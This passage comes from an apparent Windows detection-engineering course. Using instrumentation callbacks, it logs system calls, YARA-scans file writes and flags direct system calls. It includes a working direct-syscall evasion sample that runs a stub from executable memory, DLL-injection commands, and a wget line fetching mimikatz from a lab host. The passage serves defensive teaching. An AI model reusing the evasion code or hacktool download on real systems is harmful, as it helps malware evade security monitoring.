        PULONGLONG pArg5 = (PULONGLONG)((ULONG_PTR)ctx->Rsp + 0x30);
        PULONGLONG pArg6 = (PULONGLONG)((ULONG_PTR)ctx->Rsp + 0x38);

        if (pArg5 && pArg6) {
            __try {
                arg5 = *pArg5;
                arg6 = *pArg6;
            }
            __except (EXCEPTION_EXECUTE_HANDLER) {
                arg5 = 0;
                arg6 = 0;
            }
        }

        char output[512] = {};
        int len = snprintf(output, sizeof(output),
            "%s(0x%llx, 0x%llx, 0x%llx, 0x%llx, 0x%llx, 0x%llx)\n",
            symbol->Name,
            arg1, arg2, arg3, arg4, arg5, arg6);

        if (len > 0 && len < sizeof(output)) {
            DWORD written = 0;
            WriteConsoleA(hStdout, output, len, &written, NULL);
        }
    }

    active = FALSE;
    NtContinue(ctx, 0);
}
```

1. The `InstrumentationCallback` function receives a pointer to the context structure that was populated by `RtlCaptureContext`. From this context, it restores the original values of `RIP`, `RSP`, and `RCX` using the values previously saved in `gs:[0x02d8]`, `gs:[0x02e0]`, and `R10`, respectively. This ensures that once the instrumentation callback finishes executing, the thread's execution flow will resume exactly where it was originally intended to return.

2. The [`NtContinue`](https://ntdoc.m417z.com/ntcontinue) function is responsible for restoring the original thread context. To prevent recursion caused by system calls made from within the `InstrumentationCallback` itself, we use a flag named `active`. When the body of the callback is executing, `active` is set to `TRUE`, which blocks further analysis of system calls during this period and simply resumes the thread to its initial context using `NtContinue`. Once the callback finishes, `active` is reset to `FALSE`, and the thread resumes its normal execution flow using the original context.

3. The function simply retrieves the arguments according to the x64 calling convention, which places the first four arguments in `RCX`, `RDX`, `R8`, and `R9`, and the fifth and sixth arguments on the stack at offsets from `RSP`. The function also resolves the symbol corresponding to the original `RIP` value, formats the entire output using `snprintf`, and displays it directly in the process's console using `WriteConsoleA`.

We also define the function `InitInstrumentCallback`, whose sole purpose is to install the instrumentation callback using `NtSetInformationProcess`. The value `0x28` (40) is passed as the information class to refer to [`ProcessInstrumentationCallback`](https://ntdoc.m417z.com/processinfoclass#processinstrumentationcallback-40).

```cpp
bool InitInstrumentCallback()
{
    PROCESS_INSTRUMENTATION_CALLBACK_INFORMATION info;
    info.Version = 0;
    info.Reserved = 0;
    info.Callback = CallBackEntry;

    auto status = NtSetInformationProcess(GetCurrentProcess(), 0x28, &info, sizeof(info));
    if (status)
    {
        printf("NtSetInformationProcess failed with status: %x\n", status);
        return false;
    }

    return true;
}
```

Regarding `DllMain`, its sole purpose is to call `InitInstrumentCallback` in order to set up the instrumentation callback when the DLL is attached to a process:

```cpp
BOOL APIENTRY DllMain(HMODULE hModule,
    DWORD  ul_reason_for_call,
    LPVOID lpReserved
)
{
    switch (ul_reason_for_call)
    {

    case DLL_PROCESS_ATTACH:

        InitInstrumentCallback();

    case DLL_THREAD_ATTACH:
    case DLL_THREAD_DETACH:
    case DLL_PROCESS_DETACH:
        break;
    }
    return TRUE;
}
```

Once the DLL is compiled and ready for use, we create a simple PowerShell process, retrieve its PID, and inject the DLL into it using `InjectDll.exe`.

```shell
C:\> InjectDll.exe /run /pid 5384 /dllpath C:\Low-Level-Detectability\Compiled\InstrumentationCallback.dll
```

We can observe, directly on the `PowerShell` console, all the system calls that take place, along with their parameters, after they have been processed by the kernel. In this case, we see the system calls issued by `powershell.exe` while it is in its idle state:

![Command Prompt: DLL injection successful. PowerShell: Multiple NTUser function calls.](images/module-311-043.png)

Using its PID, we can locate this process's kernel object in WinDbg by using the `!process` command as follows:

```shell
lkd> !process 0n5384 0
PROCESS ffffa88b62ba4080
    SessionId: 2  Cid: 1508    Peb: 40a4bd0000  ParentCid: 15ac
    DirBase: 6ab35000  ObjectTable: ffffb28bc418fc00  HandleCount: 729.
    Image: powershell.exe
````

Next, we display the value of the `InstrumentationCallback` member from the process's kernel object, `KPROCESS`. We can see the address of our instrumentation callback's entry point. 

```shell
lkd> dt _KPROCESS ffffa88b62ba4080 InstrumentationCallback
nt!_KPROCESS
   +0x3d8 InstrumentationCallback : 0x00007ffd`d1f013f0 Void
```

When disassembling this address, we observe the instructions that make up our entry point:

```shell
lkd> u 0x00007ffd`d1f013f0 L0n10
InstrumentationCallback!CallBackEntry [C:\Low-Level-Detectability\Defensive-Artifacts\InstrumentationCallback\src\CallbackEntry.asm @ 6]:
00007ffd`d1f013f0 6548892425e0020000 mov   qword ptr gs:[2E0h],rsp
00007ffd`d1f013f9 654c891425d8020000 mov   qword ptr gs:[2D8h],r10
00007ffd`d1f01402 4c8bd1          mov     r10,rcx
00007ffd`d1f01405 4881ecd0040000  sub     rsp,4D0h
00007ffd`d1f0140c 4883e4f0        and     rsp,0FFFFFFFFFFFFFFF0h
00007ffd`d1f01410 488bcc          mov     rcx,rsp
00007ffd`d1f01413 ff15071c0000    call    qword ptr [InstrumentationCallback!_imp_RtlCaptureContext (00007ffd`d1f03020)]
00007ffd`d1f01419 4883ec20        sub     rsp,20h
00007ffd`d1f0141d e8aefcffff      call    InstrumentationCallback!InstrumentationCallback (00007ffd`d1f010d0)
00007ffd`d1f01422 cc              int     3
```

This method not only allows us to stealthily hook system calls but also to detect abnormal behaviors typically associated with evasion TTPs, such as manual system calls, which we will soon explore in this module.


# Inspecting Kernel Returns with YARA

---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **InstrumentationCallbackYara Visual Studio Project**: `C:\Low-Level-Detectability\Defensive-Artifacts\InstrumentationCallbackYara`
- **InstrumentationCallbackYara.dll**: `C:\Low-Level-Detectability\Compiled\InstrumentationCallbackYara.dll`

---

## Combining Instrumentation Callbacks to YARA

Just as we previously hooked functions like `WriteProcessMemory` in `kernel32.dll` or `NtWriteVirtualMemory` in `ntdll.dll`, we now aim to inspect the parameters of functions intercepted through the instrumentation callback. The `CallbackEntry` stub captures the complete thread context at the precise moment the kernel returns to user mode. This gives us access to the parameters of the invoked system call, with one exception: the `RAX` register. This register is the only one that gets modified, as it holds the return value (typically an [`NTSTATUS`](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-erref/596a1078-e883-4972-9bbc-49e60bebca55) code indicating the result of the system call), so its original value before the call cannot be recovered. This is not an issue, since the first four parameters are passed through `RCX`, `RDX`, `R8`, and `R9`, and any additional parameters can be retrieved from the call stack at offsets `RSP+28` for the fifth parameter, `RSP+30` for the sixth, and so on.

Let's see how to put this into practice. Here, we want to verify the legitimacy of files being downloaded, so we need to intercept the system call `NtWriteFile`. Each time [NtWriteFile](https://ntdoc.m417z.com/ntwritefile) is invoked by a thread, the switch to kernel mode takes place, and the kernel performs the file write operation. Before returning to the user-mode function that initiated the call, this is the moment where we will intervene.

The prototype of `NtWriteFile` is as follows, and it matches the prototype used by the [corresponding routine](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntifs/nf-ntifs-ntwritefile) on the kernel side. This also demonstrates how each parameter can be accessed from the captured context. Note that parameters beyond the fourth can be retrieved by resolving pointers at specific stack offsets.

```cpp
NTSYSCALLAPI
NTSTATUS
NTAPI
NtWriteFile(
    _In_ HANDLE FileHandle,                    // RCX
    _In_opt_ HANDLE Event,                     // RDX
    _In_opt_ PIO_APC_ROUTINE ApcRoutine,       // R8
    _In_opt_ PVOID ApcContext,                 // R9
    _Out_ PIO_STATUS_BLOCK IoStatusBlock,      // poi(RSP+0x28)
    _In_reads_bytes_(Length) PVOID Buffer,     // poi(RSP+0x30)
    _In_ ULONG Length,                         // poi(RSP+0x38)
    _In_opt_ PLARGE_INTEGER ByteOffset,        // poi(RSP+0x40)
    _In_opt_ PULONG Key                        // poi(RSP+0x48)  
    );
```

Here, the parameters of interest are `Buffer` (the address of the downloaded buffer to be appended to a file) and `Length` (the size of the downloaded buffer). These are the ones we will seek to intercept through the instrumentation callback.

First, we need to declare the prototype of the `ScanMemoryBuffer` function, along with a function pointer matching this prototype, which will later be resolved in the DLL's entry point (`DllMain`).

```cpp
HMODULE hYara;
typedef BOOL(*YaraScanBufferFn)(const unsigned char*, size_t);
YaraScanBufferFn ScanMemoryBuffer = nullptr;
```

The `InstrumentationCallback` function will begin by resolving the symbols of the initial `RIP` address and verifying that the values pointed to by the stack offsets `RSP+0x28` and `RSP+0x30` are not null.

Next, it retrieves the values of `Buffer` and `Length`. If the buffer size is positive and `RIP` matches either `NtWriteFile` or `ZwWriteFile`, the buffer is analyzed using `ScanMemoryBuffer` from `yaradll.dll`.

```cpp
extern "C" void InstrumentationCallback(PCONTEXT ctx) {

    ctx->Rip = __readgsqword(0x02d8);
    ctx->Rsp = __readgsqword(0x02e0);
    ctx->Rcx = ctx->R10;

    if (active) {
        NtContinue(ctx, 0);
    }

    active = TRUE;

    char symbolBuffer[sizeof(SYMBOL_INFO) + MAX_SYM_NAME];
    PSYMBOL_INFO symbol = (PSYMBOL_INFO)symbolBuffer;
    symbol->SizeOfStruct = sizeof(SYMBOL_INFO);
    symbol->MaxNameLen = MAX_SYM_NAME;

    if (SymFromAddr(GetCurrentProcess(), ctx->Rip, 0, symbol)) {

        PULONGLONG pArg5 = (PULONGLONG)((ULONG_PTR)ctx->Rsp + 0x30);
        PULONGLONG pArg6 = (PULONGLONG)((ULONG_PTR)ctx->Rsp + 0x38);

        if (pArg5 != NULL & pArg6 != NULL) {

            PVOID Buffer = (PVOID)(*pArg5);
            ULONG Length = (ULONG)(*pArg6);

            if ((!strcmp(symbol->Name, "ZwWriteFile")
                || !strcmp(symbol->Name, "NtWriteFile"))
                && Buffer && Length > 0 && ScanMemoryBuffer) {

                ScanMemoryBuffer((const unsigned char*)Buffer, Length);
            }
        }

    }

    active = FALSE;
    NtContinue(ctx, 0);
}
```

The DLL entry point will serve three main purposes at process attach time:

1. Resolve the address of `ScanMemoryBuffer` from the loaded `yaradll.dll` module.
2. Initialize the symbol handler so that `SymFromAddr` can retrieve function names from addresses.
3. Install the instrumentation callback using the `InitInstrumentCallback` function.

```cpp
BOOL APIENTRY DllMain(HMODULE hModule,
    DWORD  ul_reason_for_call,
    LPVOID lpReserved
)
{
    switch (ul_reason_for_call)
    {

    case DLL_PROCESS_ATTACH:

        hYara = GetModuleHandleA("yaradll.dll");
        if (!hYara) {
            return FALSE;
        }

        ScanMemoryBuffer = (YaraScanBufferFn)GetProcAddress(hYara, "ScanMemoryBuffer");
        if (!ScanMemoryBuffer) {
            return FALSE;
        }

        SymSetOptions(SYMOPT_DEFERRED_LOADS | SYMOPT_UNDNAME);
        if (!SymInitialize(GetCurrentProcess(), NULL, TRUE))
        {
            printf("SymInitialize failed with error %d\n", GetLastError());
            return FALSE;
        }

        InitInstrumentCallback();

    case DLL_THREAD_ATTACH:
    case DLL_THREAD_DETACH:
    case DLL_PROCESS_DETACH:
        break;
    }
    return TRUE;
}
```

Once the DLL is compiled, it is injected into a running PowerShell process whose PID was previously obtained, making sure to include the `/yara` option:

```powershell
C:\> InjectDll.exe /run /pid $pid /dllpath C:\Low-Level-Detectability\Defensive-Artifacts\x64\Release\InstrumentationCallbackYara.dll /yara

[*] Injecting libcrypto...
[+] DLL successfully loaded
[*] Injecting yaradll...
[+] DLL successfully loaded
[*] Injecting main DLL...
[+] DLL successfully loaded
[+] Injection successful
```

From the same PowerShell session, we attempt to download an executable such as [`Mimikatz.exe`](https://github.com/ParrotSec/mimikatz/blob/master/x64/mimikatz.exe). 

```powershell
PS C:\> wget http://10.10.15.190:4444/mimikatz.exe -O mimikatz.exe
```

The download is immediately detected thanks to the interception of `NtWriteFile` and the inspection of its parameters. The details of all the YARA rules involved in the detection can be viewed in `DebugView++`:

```text
=================== YARA Rule Match ==================
Timestamp: 2025-07-31 18:17:24
Rule: Windows_Hacktool_Mimikatz_1388212a
Namespace: default
Author: Elastic Security
Rule ID: 1388212a-2146-4565-b93d-4555a110364f
Fingerprint: dbbdc492c07e3b95d677044751ee4365ec39244e300db9047ac224029dfe6ab7
creation_date: 2021-04-13
last_modified: 2021-08-23
threat_name: Windows.Hacktool.Mimikatz
reference_sample: 66b4a0681cae02c302a9b6f1d611ac2df8c519d6024abdb506b4b166b93f636a
severity: 100
arch_context: x86
scan_context: file, memory
license: Elastic License v2
os: windows
=================== YARA Rule Match ==================
Timestamp: 2025-07-31 18:17:24
Rule: Windows_Hacktool_Mimikatz_1388212a
Namespace: default
Author: Elastic Security
Rule ID: 1388212a-2146-4565-b93d-4555a110364f
<SNIP>
```


# Intercepting Manual/Direct System Calls (T1106)

---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **ManualSyscalls Visual Studio Project** : `C:\Low-Level-Detectability\Malicious-Artifacts\ManualSyscalls`
- **ManualSyscalls.exe**: `C:\Low-Level-Detectability\Compiled\ManualSyscalls.exe`
- **ManualSyscallMonitor Visual Studio Project**: `C:\Low-Level-Detectability\Defensive-Artifacts\ManualSyscallMonitor`
- **ManualSyscallMonitor.dll**: `C:\Low-Level-Detectability\Compiled\ManualSyscallMonitor.dll`
- **DInvoker.exe**: `C:\Low-Level-Detectability\Challenges\DInvoker.exe`

---

The evasion dimension must be taken into account when designing defensive artifacts. The artifacts we will analyze or wish to automate analysis for may include defense evasion techniques, especially in user-mode where `nothing is trustworthy`.

Manual System Calls (also known as Direct System Calls) are a [well-known evasion technique](https://www.ired.team/offensive-security/defense-evasion/using-syscalls-directly-from-visual-studio-to-bypass-avs-edrs) and serve as a prime example of methods utilized to circumvent user-mode hooks placed by EDRs. Manual/Direct syscalls occur when the malicious program `directly invokes system calls` without traversing the API call chain, thereby evading the syscall functions provided by the NTDLL layer and the possible hooks that could have been placed on them. Instead, it initiates a direct transition to the kernel, which handles the request and returns the result to the program. Consequently, any hooks placed at the NTDLL layer remain inactive, rendering the functions inaccessible to security solution interception.

Malware that employs manual syscalls also seeks to avoid traceability of API calls (by debuggers or tools like `API Monitor`), so it is relevant for us to detect malicious programs that use this technique.

Here is a diagram illustrating how this method operates:

![Diagram of malware using direct syscalls in user-mode, bypassing EDR DLLs, with kernel handling syscall for NtAllocateVirtualMemory.](images/module-311-044.png)

Let's take the following artifact (`ManualSyscalls.exe`) as an example, which invokes the `NtAllocateVirtualMemory` system call through a manual system call. The artifact is capable of directly invoking `NtAllocateVirtualMemory` without going through `ntdll.dll`. All it needs to do is implement its own syscall stub using the same instructions as a legitimate system call stub and execute it like shellcode:

```cpp
#include <windows.h>
#include <iostream>
#include <ntstatus.h>

typedef NTSTATUS(NTAPI* _NtAllocateVirtualMemory)(
    HANDLE ProcessHandle,
    PVOID* BaseAddress,
    ULONG_PTR ZeroBits, 
    PSIZE_T RegionSize,
    ULONG AllocationType,
    ULONG Protect
    );

//1:008 > u ntdll!NtAllocateVirtualMemory l5
//ntdll!NtAllocateVirtualMemory:
//00007fff`43dcd350 4c8bd1          mov     r10, rcx
//00007fff`43dcd353 b818000000      mov     eax, 18h
//00007fff`43dcd358 f604250803fe7f01 test    byte ptr[SharedUserData + 0x308 (00000000`7ffe0308)], 1
//00007fff`43dcd360 7503            jne     ntdll!NtAllocateVirtualMemory + 0x15 (00007fff`43dcd365)
//00007fff`43dcd362 0f05            syscall

unsigned char syscall_stub[] = {
    0x4C, 0x8B, 0xD1,               //   mov     r10, rcx
    0xB8, 0x18, 0x00, 0x00, 0x00,   //   mov     eax, 18h
    0x0F, 0x05,                     //   syscall
    0xC3                            //   ret
};

int main() {
  
    SIZE_T regionSize = 0x1000;
    PVOID baseAddress = nullptr;

    void* exec = VirtualAlloc(NULL, sizeof(syscall_stub), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    memcpy(exec, syscall_stub, sizeof(syscall_stub));

    auto sysNtAllocateVirtualMemory = (_NtAllocateVirtualMemory)exec;

    NTSTATUS status = sysNtAllocateVirtualMemory(
        GetCurrentProcess(),
        &baseAddress,
        0,
        &regionSize,
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE
    );

    if (status == STATUS_SUCCESS) {
        std::cout << "Memory allocated at: " << baseAddress << std::endl;
    }
    else {
        std::cerr << "Syscall failed with status: " << std::hex << status << std::endl;
    }

    return 0;
}

```

When launching `ManualSyscalls.exe`, we can confirm that the call to `NtAllocateVirtualMemory` was successfully handled by the kernel, which returned a valid address for the newly allocated virtual memory region.

```shell
C:\>C:\Low-Level-Detectability\Compiled\ManualSyscalls.exe
Press any key to continue . . .
Memory allocated at: 000001A6F3950000
```

Open-source tools like [SysWhispers3](https://github.com/klezVirus/SysWhispers3) also aid in malware development by offering interfaces that allow direct invocation of system calls for various native functions from `ntdll.dll`.

---

## Detecting Direct/Manual System Calls

From a defensive standpoint, the detection method we are about to implement is fairly straightforward. The idea is to use instrumentation callbacks to inspect the return path from the kernel and ensure that it consistently returns to `ntdll.dll`. This helps confirm that the return is clean and not redirected elsewhere.

The following diagram summarizes the detection method we will rely on to identify manual or direct system calls:

![Diagram of program using manual syscalls with ManualSyscallMonitor.dll intercepting and checking RIP against ntdll.dll, triggering callback on kernel return.](images/module-311-045.png)

When the system call is executed and handled by the kernel, the previous value of `RIP` corresponds to the return address where the kernel was supposed to resume execution before the instrumentation callback intercepted it. The `CallbackEntry` stub captures this original `RIP` and stores it in the `InstrumentationCallbackPreviousPc` field. The `InstrumentationCallback` function then retrieves this value and checks whether it falls within the memory range of `ntdll.dll`, ensuring the return address genuinely points to `ntdll.dll` and not to a suspicious or unexpected region.

The boundaries of the `ntdll.dll` module are retrieved using `GetModuleInformation`, which takes a handle to the `ntdll.dll` module as one of its parameters. We could further refine our check on `ntdll.dll` by ensuring that `RIP` returns specifically to an address within the `.text` section of `ntdll.dll`, but the following example is sufficient to demonstrate the effectiveness of this method. 

The `InstrumentationCallback` function will be structured as follows: The Visual Studio project `ManualSyscallMonitor` contains all the code demonstrated here.

```cpp
extern "C" void InstrumentationCallback(PCONTEXT ctx) {

    ULONG_PTR pTEB = (ULONG_PTR)NtCurrentTeb();

    ctx->Rip = __readgsqword(0x02d8);
    ctx->Rsp = __readgsqword(0x02e0);
    ctx->Rcx = ctx->R10;

    if (active) { NtContinue(ctx, 0); }

    active = TRUE;

    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    MODULEINFO modInfo = { 0 };

    if (hNtdll && GetModuleInformation(GetCurrentProcess(), hNtdll, &modInfo, sizeof(modInfo)))
    {
        void* ntdllBase = modInfo.lpBaseOfDll;
        SIZE_T ntdllSize = modInfo.SizeOfImage;
        void* ntdllEnd = (BYTE*)ntdllBase + ntdllSize;

        if ((void*)ctx->Rip >= ntdllBase && (void*)ctx->Rip < ntdllEnd)
        {
            printf("[INFO] RIP = %p is within ntdll.dll\n", (void*)ctx->Rip);
        }
        else
        {
            printf("\x1b[31m[ALERT] RIP = %p is outside ntdll.dll -> possible direct syscall!\x1b[0m\n", (void*)ctx->Rip);

            char msg[256];
            snprintf(msg, sizeof(msg),
                "[ALERT] RIP = %p is outside of ntdll.dll! Possible manual system call detected.",
                (void*)ctx->Rip);
            OutputDebugStringA(msg);

        }
    }
    else
    {
        printf("[ERROR] Failed to get ntdll.dll module information\n");
    }

    active = FALSE;

    NtContinue(ctx, 0);
}
```

Nothing different from what we've done before for the rest of the DLL code, which simply sets up the instrumentation callback with `NtSetInformationProcess`: 

```cpp
bool InitInstrumentCallback()
{
    PROCESS_INSTRUMENTATION_CALLBACK_INFORMATION info;
    info.Version = 0;
    info.Reserved = 0;
    info.Callback = CallBackEntry;

    // Setting up the instrumentation callback
    auto status = NtSetInformationProcess(GetCurrentProcess(), 0x28, &info, sizeof(info));
    if (status)
    {
        printf("NtSetInformationProcess Failed with ntstatus %x\n", status);
        return false;
    }

    return true;
}


BOOL APIENTRY DllMain(HMODULE hModule,
    DWORD  ul_reason_for_call,
    LPVOID lpReserved
)
{
    switch (ul_reason_for_call)
    {

    case DLL_PROCESS_ATTACH:

        InitInstrumentCallback();

    case DLL_THREAD_ATTACH:
    case DLL_THREAD_DETACH:
    case DLL_PROCESS_DETACH:
        break;
    }
    return TRUE;
}
```

Once the DLL is compiled, all we need to do is launch the `ManualSyscalls.exe` process using `InjectDll.exe` and inject our defensive DLL into it:

```shell
C:\> InjectDll.exe /create /path C:\Low-Level-Detectability\Compiled\ManualSyscalls.exe /dllpath C:\Low-Level-Detectability\Defensive-Artifacts\x64\Release\ManualSyscallMonitor.dll
```

As soon as we press a key to trigger the direct system call execution, the DLL immediately detects it and reports it in `DebugView++`:

```text
5	59.412468	4504	ManualSyscalls.exe	[ALERT] RIP = 000002156284000A is outside of ntdll.dll! Possible manual system call detected.
```

For a more detailed inspection of the system call made and to identify exactly which system call was triggered, we can launch `ManualSyscalls.exe` from WinDbg via `File` -> `Start Debugging` -> `Launch Executable`. Once launched, we can retrieve the debugged program's PID using `tasklist`.

```shell
C:\Users\Administrator>tasklist | findstr /i "manual"
ManualSyscalls.exe            2836 RDP-Tcp#23                 2      3,316 K
```

We must remember to hit `g` so that the process can resume its execution.

```shell
0:000> g
```

The user will be prompted to press a key to continue within the terminal output.

```shell
Press any key to continue . . .
```

We then inject the DLL into it using `InjectDll.exe` by specifying the process ID and the DLL path of `ManualSyscallMonitor.dll` as follows:

```shell
C:\> InjectDll.exe /run /pid 2836 /dllpath C:\Low-Level-Detectability\Defensive-Artifacts\x64\Release\ManualSyscallMonitor.dll
```

Once the defensive DLL is injected, pressing a key triggers the direct system call execution. WinDbg then displays a message indicating the detection of an initial `RIP` value outside of `ntdll.dll` during the kernel return.

```shell
[ALERT] RIP = 0000016190FF000A is outside of ntdll.dll! Possible manual system call detected.

0:000> db 0000016190FF000A-0xA L0n11
00000161`90ff0000  4c 8b d1 b8 18 00 00 00-0f 05 c3                 L..........                                 ....

0:000> u 0000016190FF000A-0xA l0n3
0000012f`a9fd0000 4c8bd1          mov     r10,rcx
0000012f`a9fd0003 b810000000      mov     eax,18h <---
0000012f`a9fd0008 0f05            syscall
```

Examining the opcodes around this address reveals a system call stub with the syscall ID `0x18`. We can then look up this syscall ID in the [Windows x86-64 System Call Table](https://j00ru.vexillium.org/syscalls/nt/64/) (maintained by @j00ru), where the highlighted entry confirms that it corresponds to `NtAllocateVirtualMemory` across all versions of Windows 10 and Windows 11.


![Windows X86-64 System Call Table highlighting syscall ID 0x18, NtAllocateVirtualMemory.](images/module-311-046.png)


# Hardware Breakpoints & Vectored Exception Handling

---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **Hwbp Visual Studio Project**: `C:\Low-Level-Detectability\Defensive-Artifacts\Hwbp`
- **Hwbp.exe**: `C:\Low-Level-Detectability\Defensive-Artifacts\x64\Release\Hwbp.exe`
- **EvilBreakpoint.exe**: `C:\Low-Level-Detectability\Challenges\EvilBreakpoint.exe`

---

## Vectored Exception Handlers (VEH) & Hardware Breakpoints

### Exception Handling with VEHs

Windows provides two primary mechanisms for handling exceptions: [Structured Exception Handling (SEH)](https://learn.microsoft.com/en-us/cpp/cpp/structured-exception-handling-c-cpp?view=msvc-170) and [Vectored Exception Handling (VEH)](https://learn.microsoft.com/en-us/windows/win32/debug/vectored-exception-handling). SEH is a frame-based, stack-local mechanism built into the OS and supported by compiler constructs such as `__try`, `__except`, and `__finally`. When an exception occurs (such as an `access violation` or a `divide-by-zero` error), Windows walks the linked list of SEH frames on the current thread's stack to locate a suitable handler. If one is found and chooses to handle the exception, execution may either resume, or the stack can be unwound, releasing local resources as control is transferred.

The `!exchain` command in WinDbg provides insight into the current SEH chain for the active thread. It enumerates all active SEH frames, starting from the most recently registered, and displays the corresponding exception handler routines. This is particularly useful for understanding how exception dispatching will proceed. The following example illustrates how the `!exchain` command reveals the chain of Structured Exception Handlers (SEH) registered on the stack at the moment execution hits the [`VirtualQuery`](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualquery) breakpoint.

```shell
0:008> bp kernelbase!VirtualQuery

0:008> g
Breakpoint 1 hit
KERNELBASE!VirtualQuery:
00007ffc`a4f3d8e0 4053            push    rbx

0:005> k
 # Child-SP          RetAddr               Call Site
00 000000e1`b537f298 00007ffc`804075a3     KERNELBASE!VirtualQuery
01 000000e1`b537f2a0 00007ffc`80407dbf     clr!CExecutionEngine::ClrVirtualQuery+0x43
02 000000e1`b537f300 00007ffc`8040804a     clr!Thread::GetStackLowerBound+0x13
03 000000e1`b537f360 00007ffc`80408fb4     clr!Thread::SetStackLimits+0x2a
04 000000e1`b537f390 00007ffc`8040946b     clr!Thread::HasStarted+0x51
05 000000e1`b537f4a0 00007ffc`80409501     clr!SetupThread+0x305
06 000000e1`b537f570 00007ffc`804096c1     clr!SetupThreadNoThrow+0x6f
07 000000e1`b537f610 00007ffc`8033b8b5     clr!ThreadpoolMgr::WorkerThreadStart+0x1ec
08 000000e1`b537f6b0 00007ffc`a61a7614     clr!Thread::intermediateThreadProc+0x8b
09 000000e1`b537fdf0 00007ffc`a75826a1     KERNEL32!BaseThreadInitThunk+0x14
0a 000000e1`b537fe20 00000000`00000000     ntdll!RtlUserThreadStart+0x21

0:005> !exchain
11 stack frames, scanning for handlers...
Frame 0x04: clr!Thread::HasStarted+0x51 (00007ffc`80408fb4)
  ehandler clr!_CxxFrameHandler3 (00007ffc`8036c040)
Frame 0x06: clr!SetupThreadNoThrow+0x6f (00007ffc`80409501)
  ehandler clr!_CxxFrameHandler3 (00007ffc`8036c040)
Frame 0x08: clr!Thread::intermediateThreadProc+0x8b (00007ffc`8033b8b5)
  ehandler clr!_GSHandlerCheck (00007ffc`8036edd4)
Frame 0x0a: ntdll!RtlUserThreadStart+0x21 (00007ffc`a75826a1)
  ehandler ntdll!_C_specific_handler (00007ffc`a75bc7e0)
```

Unlike SEH, `Vectored Exception Handling (VEH)` is `process-wide` and not tied to individual stack frames. VEH handlers are registered globally using [`AddVectoredExceptionHandler`](https://learn.microsoft.com/en-us/windows/win32/api/errhandlingapi/nf-errhandlingapi-addvectoredexceptionhandler) and are invoked before any SEH frames are examined. Multiple vectored handlers may be registered, and they are executed in the order of registration. The first handler to return `EXCEPTION_CONTINUE_EXECUTION` terminates the exception dispatch, preventing further handlers from being invoked. This makes VEH particularly useful for global exception monitoring, defensive instrumentation, or catching exceptions that may not be handled locally.

VEH operates above SEH in Windows' exception dispatching hierarchy. When an exception is raised, `any registered VEH routines are called first`. If none of them handle the exception, Windows proceeds to the thread-local SEH chain. Because VEH is not frame-based, it allows an application to intercept exceptions regardless of the current execution context, enabling `broad exception coverage across all threads` before stack unwinding begins.

#### Hardware Breakpoints

Hardware breakpoints on Windows are special debug triggers set using the [CPU’s debug registers](https://en.wikipedia.org/wiki/X86_debug_register) (`DR0`–`DR3` for addresses, `DR7` for control), which allow `monitoring of code execution` or `read/write memory access` without modifying program instructions.

When the CPU detects an address or access match, it raises a debug exception (`EXCEPTION_SINGLE_STEP`), this exception invokes `any registered Vectored Exception Handlers` before reaching Structured Exception Handlers. 

From a defensive standpoint, VEH provides a `process-wide early interception mechanism` that will allow us to catch potential malicious memory `reads`, `writes`, or `executions`, as well as inspect a thread’s context at the moment a hardware breakpoint is triggered, offering valuable insights into the runtime behavior.

#### Debug Registers

Hardware breakpoints in the x86/x64 architecture are built on a dedicated set of CPU registers known as debug registers (`DR0` through `DR7`). The registers `DR0` to `DR3` each store a linear address where a hardware breakpoint is set for which a specific access should trigger a debug exception.

The `DR7` register is central to configuring these breakpoints. It defines the conditions under which each breakpoint should fire (`execution`, `read`, `write`), the size of the memory operand to watch (`1`, `2`, `4`, or `8` bytes), and whether the breakpoint is enabled locally (per thread) or globally (across all threads).

The `DR6` register serves as a status report, indicating which debug condition was triggered.

The remaining registers, `DR4` and `DR5`, are reserved and not used in modern implementations.

| Register | Purpose                   | Description                                                                                                                                                                                           |
| -------- | ------------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `DR0`  | Breakpoint address 0      | Stores the linear address for breakpoint #0                                                                                                                                                           |
| `DR1`  | Breakpoint address 1      | Stores the linear address for breakpoint #1                                                                                                                                                           |
| `DR2`  | Breakpoint address 2      | Stores the linear address for breakpoint #2                                                                                                                                                           |
| `DR3`  | Breakpoint address 3      | Stores the linear address for breakpoint #3                                                                                                                                                           |
| `DR6`  | Debug status (B0–B3 bits) | Indicates which of the four breakpoints has been hit; also includes status flags like single‑step, task switch, and DR access detection |
| `DR7`  | Debug control             | Enables/disables breakpoints (local/global), configures trigger type (execution/read/write) and size per breakpoint                                          |

#### DR7 Control Register

The `DR7` register configures the behavior of hardware breakpoints stored in `DR0` through `DR3`. It includes control bits that enable each breakpoint either locally (`L0`–`L3`), affecting only the current thread, or globally (`G0`–`G3`), applying across all threads. Each breakpoint also has a pair of `R/W` bits that define the trigger condition, whether the breakpoint activates on instruction execution, memory write, or both read and write access. Additionally, the `LEN` bits specify the size of the monitored memory region, which can be `1`, `2`, `4`, or up to `8` bytes. 

